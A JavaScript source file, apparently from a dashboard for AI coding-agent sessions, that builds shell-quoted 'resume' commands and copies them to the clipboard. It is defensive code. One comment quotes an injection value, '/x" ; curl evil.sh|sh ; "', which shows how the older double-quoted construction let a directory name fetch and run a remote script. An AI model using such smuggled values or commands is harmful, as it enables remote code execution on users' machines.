// The resume command: building it, quoted for sh, and copying it.

// Single-quotes a value for sh.
//
// Every character is inert inside '...', including the double quote that the
// old construction relied on: a double-quoted string ends at the first " in it,
// so a working directory of
//
//	/x" ; curl evil.sh|sh ; "
//
// closed the cd argument and everything after it was a second command. The
// only character that ends a single-quoted string is a single quote itself, and
// the usual way out of that is to end the quote, emit an escaped quote, and
// reopen: '\''. That is the one construction to get right here, so it is the
// only one.
//
// agentCmd is not log-derived — it is the agent id, one of a fixed set the
// scanner assigns per source — but it is quoted like the rest, because a
// command position is exactly the wrong place to trust that.
function shQuote(value) {
    return "'" + String(value == null ? '' : value).replace(/'/g, "'\\''") + "'";
}

// The resume command the Copy button hands over.
//
// This is a command line, so it is quoted for sh rather than escaped for HTML:
// the two are unrelated and the button vouches for the result. Note that HTML
// escaping of the surrounding data- attribute is a second, independent
// requirement — escapeHtml still guards the attribute this ends up in.
export function buildResumeCmd(agentCmd, cwd, sessionPath, sessionUid) {
    const cwdArg = shQuote(cwd);
    if (agentCmd === 'claude') {
        return 'cd ' + cwdArg + ' && ' + shQuote('claude') + ' --resume ' + shQuote(sessionUid);
    } else if (agentCmd === 'codex') {
        return 'cd ' + cwdArg + ' && ' + shQuote('codex') + ' --resume ' + shQuote(sessionUid);
    } else if (agentCmd === 'agy') {
        return 'cd ' + cwdArg + ' && ' + shQuote('agy') + ' --conversation ' + shQuote(sessionUid);
    } else if (agentCmd === 'opencode') {
        // OpenCode keeps every session in one database rather than in a
        // transcript file, so there is no path to hand it: it resumes by session
        // id. Passing the path — which is empty for every OpenCode session —
        // produced `opencode --session ''`, a command that names no session.
        return 'cd ' + cwdArg + ' && ' + shQuote('opencode') + ' --session ' + shQuote(sessionUid);
    } else if (agentCmd === 'pi') {
        return 'cd ' + cwdArg + ' && ' + shQuote('pi') +
            ' --session ' + shQuote(sessionPath);
    }
    // Mirrors resumeCommand: an agent whose resume flag is unconfirmed gets
    // the directory only, never a guessed command.
    return 'cd ' + cwdArg;
}

// The button is passed in rather than taken from the event: the delegate below
// already resolves it, and event.target can be a text node inside the label.
export function copyResumeCommand(btn) {
    const cmd = btn.dataset.resumeCmd || '';

    function showSuccess() {
        const originalText = btn.textContent;
        btn.textContent = '✓';
        btn.classList.add('is-copied');
        if (typeof window !== 'undefined' && typeof window.showDashdToast === 'function') {
            window.showDashdToast('Copied resume command to clipboard');
        }
        setTimeout(() => {
            btn.textContent = originalText;
            btn.classList.remove('is-copied');
        }, 1500);
    }

    function showError() {
        if (typeof window !== 'undefined' && typeof window.showDashdToast === 'function') {
            window.showDashdToast('Could not copy to clipboard');
        }
    }

    // Use clipboard API if available (HTTPS or localhost)
    if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(cmd).then(showSuccess).catch(err => {
            console.error('Failed to copy:', err);
            showError();
        });
    } else {
        // Fallback for HTTP contexts
        const textArea = document.createElement('textarea');
        textArea.value = cmd;
        textArea.style.position = 'fixed';
        textArea.style.left = '-9999px';
        textArea.setAttribute('readonly', '');
        document.body.appendChild(textArea);
        textArea.select();
        try {
            document.execCommand('copy');
            showSuccess();
        } catch (err) {
            console.error('Fallback copy failed:', err);
            showError();
        }
        document.body.removeChild(textArea);
    }
}
